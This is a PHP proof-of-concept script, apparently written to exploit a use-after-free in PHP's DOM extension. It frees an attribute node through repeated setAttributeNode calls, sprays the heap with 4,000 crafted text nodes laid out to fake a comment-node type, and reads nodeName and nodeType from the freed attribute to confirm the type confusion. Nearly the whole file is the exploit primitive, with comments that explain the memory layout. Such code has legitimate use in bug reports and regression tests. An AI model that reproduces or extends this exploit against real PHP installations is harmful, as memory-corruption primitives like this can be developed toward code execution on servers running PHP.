<?php
error_reporting(0);
register_shutdown_function(function(){ exit(0); });

$dom1 = Dom\HTMLDocument::createEmpty();
$a1 = $dom1->createAttribute("my-attribute");
$c = $dom1->appendChild($dom1->createElement("container"));
$a2 = $dom1->createAttribute("my-attribute");
$a4 = $dom1->createAttributeNS("urn:a", "my-attribute");
$c->setAttributeNode($a1);
$c->setAttributeNode($a4);
@$c->setAttributeNode($a2);
@$c->setAttributeNode($a1);  // FREE a2

// Spray with XML_COMMENT_NODE type (8) — nodeName should return "#comment"
$base = str_repeat("\x01", 95);
$base[8] = "\x08"; // XML_COMMENT_NODE
$base[9] = "\x00"; $base[10] = "\x00"; $base[11] = "\x00";
for ($j = 0; $j < 8; $j++) $base[40 + $j] = "\x01"; // parent non-null

$spray = [];
for ($i = 0; $i < 4000; $i++) {
    $spray[] = $dom1->createTextNode($base);
}

// Check type confusion: if spray worked, type=8 → "#comment", else type=2 → "my-attribute"
$name = @$a2->nodeName;
echo "name=$name\n";

// Also check nodeType which reads from offset 8
$type = @$a2->nodeType;
echo "type=$type\n";
